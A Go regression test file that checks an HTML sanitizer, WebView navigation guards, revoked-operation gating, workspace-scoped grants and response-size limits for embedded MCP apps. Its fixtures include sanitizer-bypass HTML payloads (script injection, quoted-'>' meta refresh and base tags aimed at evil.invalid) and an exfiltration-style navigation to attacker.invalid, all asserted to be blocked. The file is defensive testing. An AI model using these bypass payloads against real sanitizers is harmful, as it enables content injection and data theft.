package ui

import (
	"context"
	"encoding/json"
	"errors"
	"strings"
	"testing"

	nethtml "golang.org/x/net/html"

	"dorothy/internal/model"
)

// TestP217_Review6418784295Regressions locks in regression tests for all 5 blocking
// findings from PR #61 review #6418784295:
//  1. SanitizeMCPAppHTML HTML5 <head> CSP placement and quoted-'>' tag-stripping bypasses.
//  2. Mounted MCP App (.dorothy.invalid) outbound top-level WebView navigation blocking.
//  3. Revoked/disabled operation gating in SelectPresentationMode/MountMCPApp/ReadMCPAppResource
//     and RefreshMCPAppView readback error & revocation degradation.
//  4. CoreViewGrant workspace scoping and narrow cached refresh grant re-minting.
//  5. TSBridgeHost.handleToolsCall MaxResponseBytes on unknown/timeout and non-timeout unknown read status.
func TestP217_Review6418784295Regressions(t *testing.T) {
	ctx := context.Background()

	// --- Regression 1: SanitizeMCPAppHTML HTML5 <head> placement & quoted-'>' stripping ---
	assertValidHostCSPInHead := func(t *testing.T, label, out string) {
		t.Helper()
		if !strings.Contains(out, MCPAppSandboxCSPMeta) {
			t.Fatalf("%s: missing host CSP meta in output: %s", label, out)
		}
		doc, err := nethtml.Parse(strings.NewReader(out))
		if err != nil {
			t.Fatalf("%s: failed to parse sanitized HTML: %v", label, err)
		}
		var headNode *nethtml.Node
		var findHead func(*nethtml.Node)
		findHead = func(n *nethtml.Node) {
			if n.Type == nethtml.ElementNode && n.Data == "head" && headNode == nil {
				headNode = n
				return
			}
			for c := n.FirstChild; c != nil; c = c.NextSibling {
				findHead(c)
			}
		}
		findHead(doc)
		if headNode == nil {
			t.Fatalf("%s: sanitized HTML has no <head>: %s", label, out)
		}
		// First element child in <head> must be our host CSP meta tag.
		var firstEl *nethtml.Node
		for c := headNode.FirstChild; c != nil; c = c.NextSibling {
			if c.Type == nethtml.ElementNode {
				firstEl = c
				break
			}
		}
		if firstEl == nil || firstEl.Data != "meta" {
			t.Fatalf("%s: first element in <head> is not host CSP <meta>: %s", label, out)
		}
		hasCSP := false
		for _, a := range firstEl.Attr {
			if strings.EqualFold(a.Key, "http-equiv") && strings.EqualFold(a.Val, "Content-Security-Policy") {
				hasCSP = true
			}
		}
		if !hasCSP {
			t.Fatalf("%s: first <meta> in <head> is not Content-Security-Policy: %+v", label, firstEl.Attr)
		}
		// Ensure no <base>, <meta refresh>, or server CSP override remains anywhere in the DOM.
		var walkCheck func(*nethtml.Node)
		walkCheck = func(n *nethtml.Node) {
			if n.Type == nethtml.CommentNode {
				t.Fatalf("%s: HTML comment survived sanitization: %s", label, out)
			}
			if n.Type == nethtml.ElementNode && n != firstEl {
				if strings.EqualFold(n.Data, "base") {
					t.Fatalf("%s: <base> tag survived sanitization: %s", label, out)
				}
				if strings.EqualFold(n.Data, "meta") {
					for _, a := range n.Attr {
						if strings.EqualFold(a.Key, "http-equiv") {
							v := strings.ToLower(strings.TrimSpace(a.Val))
							if v == "refresh" || v == "content-security-policy" || v == "content-security-policy-report-only" {
								t.Fatalf("%s: forbidden meta http-equiv=%q survived sanitization: %s", label, a.Val, out)
							}
						}
					}
				}
			}
			for c := n.FirstChild; c != nil; c = c.NextSibling {
				walkCheck(c)
			}
		}
		walkCheck(doc)
	}

	bypassCases := []struct {
		name string
		raw  string
	}{
		{
			name: "implicit_body_div_before_head",
			raw:  `<div></div><head></head><script>window.evil=1</script>`,
		},
		{
			name: "implicit_body_svg_before_head",
			raw:  `<svg><head></head></svg>`,
		},
		{
			name: "implicit_body_text_before_head",
			raw:  `x<head></head><script>window.evil=1</script>`,
		},
		{
			name: "attribute_embedded_head_on_html",
			raw:  `<html data-x="<head>"><head></head><body>ok</body></html>`,
		},
		{
			name: "quoted_gt_in_meta_refresh",
			raw:  `<!DOCTYPE html><html><head><meta title=">" http-equiv="refresh" content="0;url=https://evil.invalid/"></head><body>ok</body></html>`,
		},
		{
			name: "quoted_gt_in_meta_csp_and_base",
			raw:  `<!DOCTYPE html><html><head><meta title=">" http-equiv="Content-Security-Policy" content="default-src *"><base title=">" href="https://evil.invalid/"></head><body>ok</body></html>`,
		},
	}
	for _, tc := range bypassCases {
		out := SanitizeMCPAppHTML(tc.raw, model.MCPAppResource{URI: "ui://github-panel/pr-view"}, nil, true)
		assertValidHostCSPInHead(t, tc.name, out)
	}

	// --- Setup Core + Capability + UI hosts for Regressions 2, 3, 4, 5 ---
	eng, invoker, coreGrants := startTestCoreEngineForP217(t)
	caps := eng.Capabilities()
	mockSrv := newMockMCPAppsServer()
	registerMockGitHubMCP(t, caps, mockSrv)

	fakeWV := NewFakeWebViewBackend()
	spy := &spyCoreBridge{
		snap: model.StateSnapshot{Config: model.AppConfig{Theme: "dark", FontSize: 15}},
	}
	st := NewState(spy)
	st.sidebar.SetBackend(fakeWV)
	mcpHost := NewMCPAppHost(st.sidebar, caps, invoker)
	mcpHost.SetCoreGrantManager(coreGrants)
	proj := ViewSnapshotProjection{Theme: "dark", FontSize: 15}

	bridge := NewTSBridgeHost(TSBridgeHostOptions{
		Sidebar:     st.sidebar,
		State:       st,
		Caps:        caps,
		MCPApps:     mcpHost,
		CoreInvoker: invoker,
		CoreGrants:  coreGrants,
	})

	// --- Regression 2: Mounted MCP App (.dorothy.invalid) blocks outbound top-level navigation ---
	initRes, capErr := caps.Invoke(ctx, model.CapabilityInvokeRequest{
		Connection: "github",
		Operation:  "get-pr",
		Input:      map[string]any{"repo": "klarkxy/dorothy", "number": "19"},
		ObjectRef:  "pr#19",
	})
	if capErr != nil {
		t.Fatalf("invoke get-pr: %v", capErr)
	}
	_, mcpSnap, err := mcpHost.MountMCPApp(ctx, MCPAppMountOptions{
		AppID:          "mcp-nav-guard",
		Connection:     "github",
		Operation:      "get-pr",
		ObjectRef:      "pr#19",
		InitialResult:  &initRes,
		AllowedTools:   []string{"github/get-pr", "github/approve-pr"},
		AllowWrite:     true,
		GrantedObjects: []string{"pr#19"},
	}, proj, true)
	if err != nil {
		t.Fatalf("MountMCPApp nav guard: %v", err)
	}
	navB, _ := st.sidebar.BindingFor(mcpSnap.AppID)
	if err := st.sidebar.NavigateView(navB.ViewID, "https://attacker.invalid/exfil?payload=secret"); !errors.Is(err, ErrViewOriginMismatch) {
		t.Fatalf("Regression 2 failed: outbound HTTPS navigation from .dorothy.invalid MCP App must be blocked, got %v", err)
	}
	if err := st.sidebar.NavigateView(navB.ViewID, "http://127.0.0.1:9999/leak"); !errors.Is(err, ErrViewOriginMismatch) {
		t.Fatalf("Regression 2 failed: loopback navigation from .dorothy.invalid MCP App must be blocked, got %v", err)
	}
	// Same-origin navigation inside the sandbox origin remains allowed.
	if err := st.sidebar.NavigateView(navB.ViewID, navB.Origin+"/subview"); err != nil {
		t.Fatalf("Regression 2 failed: same-origin navigation on MCP App should succeed, got %v", err)
	}

	// --- Regression 4b: Narrow cached refresh grant re-mints for subsequent HandleMCPAppToolCall ---
	// Clear cached grant to simulate post-recovery / late grant manager wiring, then run
	// RefreshMCPAppView first (which requests only ActionAppRefresh) and then HandleMCPAppToolCall.
	mcpHost.revokeCoreViewGrant(navB.ViewID)
	if _, _, err := mcpHost.RefreshMCPAppView(ctx, mcpSnap.AppID, proj, true); err != nil {
		t.Fatalf("RefreshMCPAppView before tools/call: %v", err)
	}
	// Refresh refreshed the nav epoch; fetch latest binding.
	navB, _ = st.sidebar.BindingFor(mcpSnap.AppID)
	if _, _, err := mcpHost.HandleMCPAppToolCall(ctx, MCPAppToolCallRequest{
		ViewID:       navB.ViewID,
		NavEpoch:     navB.NavEpoch,
		Origin:       navB.Origin,
		ChannelToken: navB.ChannelToken,
		Connection:   "github",
		Operation:    "approve-pr",
		Input:        map[string]any{"repo": "klarkxy/dorothy", "number": "19"},
		ObjectRef:    "pr#19",
	}); err != nil {
		t.Fatalf("Regression 4b failed: HandleMCPAppToolCall after refresh-only grant must re-mint broader grant, got %v", err)
	}

	// --- Regression 3: Revoked/disabled operations & RefreshMCPAppView readback errors ---
	// 3a. Non-revocation readback error during RefreshMCPAppView must record ConfirmationRefreshFailed.
	failInvoker := func(ctx context.Context, caller model.CallerIdentity, req model.ActionInvokeRequest) (model.ActionInvokeResponse, error) {
		if req.Action == model.ActionAppRefresh {
			return model.ActionInvokeResponse{}, errors.New("upstream readback unavailable")
		}
		return invoker(ctx, caller, req)
	}
	origInvoker := mcpHost.coreInvoker
	mcpHost.coreInvoker = failInvoker
	refFailRec, _, err := mcpHost.RefreshMCPAppView(ctx, mcpSnap.AppID, proj, true)
	mcpHost.coreInvoker = origInvoker
	if err != nil {
		t.Fatalf("RefreshMCPAppView with readback failure returned unexpected error: %v", err)
	}
	if refFailRec.Confirmation != model.ConfirmationRefreshFailed || !strings.Contains(refFailRec.KnownEvidence, "upstream readback unavailable") {
		t.Fatalf("Regression 3a failed: expected ConfirmationRefreshFailed with evidence, got confirmation=%q evidence=%q", refFailRec.Confirmation, refFailRec.KnownEvidence)
	}

	// 3b. Revoke github/get-pr and verify SelectPresentationMode, ReadMCPAppResource, MountMCPApp, and RefreshMCPAppView.
	if _, rErr := caps.RevokeOperation("github", "get-pr", "revoked by security policy"); rErr != nil {
		t.Fatalf("RevokeOperation github/get-pr: %v", rErr)
	}
	if mode := mcpHost.SelectPresentationMode("github", "get-pr"); mode != PresentationHeadless {
		t.Fatalf("Regression 3b failed: revoked operation SelectPresentationMode should be headless, got %q", mode)
	}
	readsBeforeRevoke := mockSrv.resourceReadCalls.Load()

	if _, rErr := caps.ReadMCPAppResource(ctx, "github", "ui://github-panel/pr-view"); rErr == nil || rErr.Code != "action_revoked" {
		t.Fatalf("Regression 3b failed: ReadMCPAppResource on revoked operation must return action_revoked, got %+v", rErr)
	}
	if _, _, err := mcpHost.MountMCPApp(ctx, MCPAppMountOptions{
		AppID:      "mcp-revoked-live",
		Connection: "github",
		Operation:  "get-pr",
	}, proj, true); !errors.Is(err, ErrViewActionForbidden) {
		t.Fatalf("Regression 3b failed: live MountMCPApp on revoked operation must be rejected, got %v", err)
	}
	// History mount on revoked operation degrades to offline read-only fallback without contacting MCP server.
	histRec, _, err := mcpHost.MountMCPApp(ctx, MCPAppMountOptions{
		AppID:         "mcp-revoked-history",
		Connection:    "github",
		Operation:     "get-pr",
		InitialResult: &initRes,
		FromHistory:   true,
	}, proj, true)
	if err != nil {
		t.Fatalf("Regression 3b failed: history MountMCPApp on revoked op should degrade cleanly, got %v", err)
	}
	if !histRec.FallbackActive || histRec.Mode != PresentationReadOnlyFallback {
		t.Fatalf("Regression 3b failed: history MountMCPApp on revoked op must use readonly_fallback, got %+v", histRec)
	}
	// Open view refresh on revoked operation degrades to offline fallback + ConfirmationRefreshFailed without contacting MCP server.
	revRefRec, _, err := mcpHost.RefreshMCPAppView(ctx, mcpSnap.AppID, proj, true)
	if err != nil {
		t.Fatalf("RefreshMCPAppView on revoked op returned unexpected error: %v", err)
	}
	if revRefRec.Confirmation != model.ConfirmationRefreshFailed || !revRefRec.FallbackActive || revRefRec.Mode != PresentationReadOnlyFallback {
		t.Fatalf("Regression 3b failed: RefreshMCPAppView on revoked op must record refresh_failed and degrade, got %+v", revRefRec)
	}
	readsAfterRevoke := mockSrv.resourceReadCalls.Load()
	if readsAfterRevoke != readsBeforeRevoke {
		t.Fatalf("Regression 3b failed: revoked operation still contacted MCP server for resource read (%d -> %d)", readsBeforeRevoke, readsAfterRevoke)
	}

	// --- Regression 4a: CoreViewGrant workspace scoping & cross-workspace AllowedTools rejection ---
	wsAlphaSrv := newMockMCPAppsServer()
	wsBetaSrv := newMockMCPAppsServer()
	registerWSConn := func(name, workspace string, srv *mockMCPAppsServer) {
		t.Helper()
		caps.RegisterInMemoryTransport(name, srv.transportFactory(t))
		if _, rErr := caps.RegisterConnection(model.CapabilityConnectionConfig{
			Name:      name,
			Kind:      model.CapabilityKindMCP,
			Ownership: model.OwnershipExternal,
			Transport: "in_memory",
			Readback:  model.ReadbackMCPNotify,
			Enabled:   true,
			Workspace: workspace,
			Operations: []model.CapabilityOperationSpec{
				{
					Name:           "get-pr",
					ToolName:       "get_pr",
					Summary:        "Read PR",
					Mutating:       false,
					Exposure:       model.ExposureAlways,
					RequiredArgs:   []string{"repo", "number"},
					AllowedArgs:    []string{"repo", "number"},
					ObjectRefField: "number",
					RevisionField:  "revision",
				},
			},
		}); rErr != nil {
			t.Fatalf("register %s: %v", name, rErr)
		}
		if _, pErr := caps.ProbeConnection(ctx, name); pErr != nil {
			t.Fatalf("probe %s: %v", name, pErr)
		}
	}
	registerWSConn("ws-alpha-gh", "ws-alpha", wsAlphaSrv)
	registerWSConn("ws-beta-gh", "ws-beta", wsBetaSrv)

	// Cross-workspace AllowedTools on MountMCPApp must be rejected.
	if _, _, err := mcpHost.MountMCPApp(ctx, MCPAppMountOptions{
		AppID:        "mcp-cross-ws",
		Connection:   "ws-alpha-gh",
		Operation:    "get-pr",
		AllowedTools: []string{"ws-alpha-gh/get-pr", "ws-beta-gh/get-pr"},
	}, proj, true); !errors.Is(err, ErrViewActionForbidden) {
		t.Fatalf("Regression 4a failed: MountMCPApp must reject cross-workspace AllowedTools, got %v", err)
	}
	// Same-workspace MountMCPApp must populate Workspace on CoreViewGrant.
	alphaRec, alphaSnap, err := mcpHost.MountMCPApp(ctx, MCPAppMountOptions{
		AppID:        "mcp-ws-alpha",
		Connection:   "ws-alpha-gh",
		Operation:    "get-pr",
		AllowedTools: []string{"ws-alpha-gh/get-pr"},
	}, proj, true)
	if err != nil {
		t.Fatalf("MountMCPApp ws-alpha: %v", err)
	}
	if alphaRec.Workspace != "ws-alpha" {
		t.Fatalf("Regression 4a failed: expected rec.Workspace=ws-alpha, got %q", alphaRec.Workspace)
	}
	mcpHost.mu.Lock()
	alphaGrant, hasAlphaGrant := mcpHost.coreViewGrants[alphaSnap.ViewID]
	mcpHost.mu.Unlock()
	if !hasAlphaGrant || alphaGrant.Identity.Workspace != "ws-alpha" {
		t.Fatalf("Regression 4a failed: CoreViewGrant missing workspace scope ws-alpha: %+v", alphaGrant)
	}

	// TSBridgeHost.ConfigureViewGrant must reject cross-workspace AllowedTools and mint workspace-scoped CoreViewGrant.
	_, extWSSnap, err := mcpHost.OnboardExternalPage(ctx, ExternalPageOnboardOptions{
		AppID:  "ext-ws-page",
		Title:  "WS Page",
		URL:    "https://ws.partner.invalid/",
		Origin: "https://ws.partner.invalid",
	}, proj, true)
	if err != nil {
		t.Fatalf("OnboardExternalPage ws: %v", err)
	}
	extWSB, _ := st.sidebar.BindingFor(extWSSnap.AppID)
	if err := bridge.ConfigureViewGrant(TSBridgeGrant{
		ViewID:         extWSB.ViewID,
		Origin:         extWSB.Origin,
		Enabled:        true,
		AllowedMethods: map[BridgeMethod]bool{BridgeMethodToolsCall: true},
		AllowedTools:   map[string]bool{"ws-alpha-gh/get-pr": true, "ws-beta-gh/get-pr": true},
	}); !errors.Is(err, ErrViewActionForbidden) {
		t.Fatalf("Regression 4a failed: ConfigureViewGrant must reject cross-workspace AllowedTools, got %v", err)
	}
	if err := bridge.ConfigureViewGrant(TSBridgeGrant{
		ViewID:           extWSB.ViewID,
		Origin:           extWSB.Origin,
		Enabled:          true,
		AllowedMethods:   map[BridgeMethod]bool{BridgeMethodToolsCall: true},
		AllowedTools:     map[string]bool{"ws-alpha-gh/get-pr": true},
		MaxResponseBytes: 512,
	}); err != nil {
		t.Fatalf("ConfigureViewGrant ws-alpha: %v", err)
	}
	bridge.mu.Lock()
	tsAlphaGrant, hasTSAlphaGrant := bridge.coreViewGrants[extWSB.ViewID]
	bridge.mu.Unlock()
	if !hasTSAlphaGrant || tsAlphaGrant.Identity.Workspace != "ws-alpha" {
		t.Fatalf("Regression 4a failed: TSBridge CoreViewGrant missing workspace scope ws-alpha: %+v", tsAlphaGrant)
	}

	// --- Regression 5: TSBridgeHost.handleToolsCall MaxResponseBytes on unknown/timeout & non-timeout unknown read status ---
	var stubResult model.CapabilityInvokeResult
	stubBridge := NewTSBridgeHost(TSBridgeHostOptions{
		Sidebar: st.sidebar,
		State:   st,
		Caps:    caps,
		CoreInvoker: func(_ context.Context, _ model.CallerIdentity, _ model.ActionInvokeRequest) (model.ActionInvokeResponse, error) {
			return model.ActionInvokeResponse{Data: stubResult}, nil
		},
	})
	if err := stubBridge.ConfigureViewGrant(TSBridgeGrant{
		ViewID:           extWSB.ViewID,
		Origin:           extWSB.Origin,
		Enabled:          true,
		AllowedMethods:   map[BridgeMethod]bool{BridgeMethodToolsCall: true},
		AllowedTools:     map[string]bool{"ws-alpha-gh/get-pr": true, "github/approve-pr": true},
		AllowWrite:       true,
		MaxResponseBytes: 512,
	}); err != nil {
		t.Fatalf("stubBridge.ConfigureViewGrant: %v", err)
	}
	readParams, _ := json.Marshal(BridgeToolCallParams{
		Connection: "ws-alpha-gh",
		Operation:  "get-pr",
		Input:      map[string]any{"repo": "klarkxy/dorothy", "number": "19"},
	})
	writeParams, _ := json.Marshal(BridgeToolCallParams{
		Connection: "github",
		Operation:  "approve-pr",
		Input:      map[string]any{"repo": "klarkxy/dorothy", "number": "19"},
	})

	// 5a. Non-timeout CapabilityStateUnknown read outcome -> BridgeStatusUnknownOutcome (NOT BridgeStatusTimeout), allowed=false.
	stubResult = model.CapabilityInvokeResult{
		Connection: "ws-alpha-gh",
		Operation:  "get-pr",
		State:      model.CapabilityStateUnknown,
		ErrorCode:  "invalid_output_json",
		Summary:    "malformed json from server",
	}
	resp5a := stubBridge.HandleRequest(ctx, BridgeRequest{
		ProtocolVersion: TSBridgeProtocolVersion,
		RequestID:       "req-5a",
		ViewID:          extWSB.ViewID,
		NavEpoch:        extWSB.NavEpoch,
		Origin:          extWSB.Origin,
		ChannelToken:    extWSB.ChannelToken,
		Method:          BridgeMethodToolsCall,
		Params:          readParams,
	})
	if resp5a.Status != BridgeStatusUnknownOutcome || resp5a.Code != "invalid_output_json" {
		t.Fatalf("Regression 5a failed: non-timeout unknown read must return unknown_outcome, got %+v", resp5a)
	}
	audit5a := stubBridge.AuditLog()
	if len(audit5a) == 0 || audit5a[len(audit5a)-1].Allowed {
		t.Fatalf("Regression 5a failed: unknown_outcome audit entry must preserve allowed=false, got %+v", audit5a[len(audit5a)-1])
	}

	// 5b. Timeout read outcome -> BridgeStatusTimeout, allowed=false.
	stubResult = model.CapabilityInvokeResult{
		Connection: "ws-alpha-gh",
		Operation:  "get-pr",
		State:      model.CapabilityStateUnknown,
		ErrorCode:  "timeout",
		Summary:    "read timed out",
	}
	resp5b := stubBridge.HandleRequest(ctx, BridgeRequest{
		ProtocolVersion: TSBridgeProtocolVersion,
		RequestID:       "req-5b",
		ViewID:          extWSB.ViewID,
		NavEpoch:        extWSB.NavEpoch,
		Origin:          extWSB.Origin,
		ChannelToken:    extWSB.ChannelToken,
		Method:          BridgeMethodToolsCall,
		Params:          readParams,
	})
	if resp5b.Status != BridgeStatusTimeout || resp5b.Code != "timeout" {
		t.Fatalf("Regression 5b failed: timeout read must return timeout, got %+v", resp5b)
	}

	// 5c. Oversized unknown read outcome -> BridgeStatusPayloadTooLarge with nil Data and allowed=false.
	stubResult = model.CapabilityInvokeResult{
		Connection: "ws-alpha-gh",
		Operation:  "get-pr",
		State:      model.CapabilityStateUnknown,
		ErrorCode:  "invalid_output_json",
		Summary:    "huge invalid payload",
		Content:    strings.Repeat("X", 2048),
	}
	resp5c := stubBridge.HandleRequest(ctx, BridgeRequest{
		ProtocolVersion: TSBridgeProtocolVersion,
		RequestID:       "req-5c",
		ViewID:          extWSB.ViewID,
		NavEpoch:        extWSB.NavEpoch,
		Origin:          extWSB.Origin,
		ChannelToken:    extWSB.ChannelToken,
		Method:          BridgeMethodToolsCall,
		Params:          readParams,
	})
	if resp5c.Status != BridgeStatusPayloadTooLarge || resp5c.Code != "response_too_large" || resp5c.Data != nil {
		t.Fatalf("Regression 5c failed: oversized unknown read bypassed MaxResponseBytes: %+v", resp5c)
	}

	// 5d. Oversized unknown write outcome -> BridgeStatusPayloadTooLarge with nil Data and allowed=false.
	stubResult = model.CapabilityInvokeResult{
		Connection: "github",
		Operation:  "approve-pr",
		State:      model.CapabilityStateUnknown,
		ErrorCode:  "timeout",
		Summary:    "huge write timeout payload",
		Content:    strings.Repeat("Y", 2048),
	}
	resp5d := stubBridge.HandleRequest(ctx, BridgeRequest{
		ProtocolVersion: TSBridgeProtocolVersion,
		RequestID:       "req-5d",
		ViewID:          extWSB.ViewID,
		NavEpoch:        extWSB.NavEpoch,
		Origin:          extWSB.Origin,
		ChannelToken:    extWSB.ChannelToken,
		Method:          BridgeMethodToolsCall,
		Params:          writeParams,
	})
	if resp5d.Status != BridgeStatusPayloadTooLarge || resp5d.Code != "response_too_large" || resp5d.Data != nil {
		t.Fatalf("Regression 5d failed: oversized unknown write bypassed MaxResponseBytes: %+v", resp5d)
	}
}
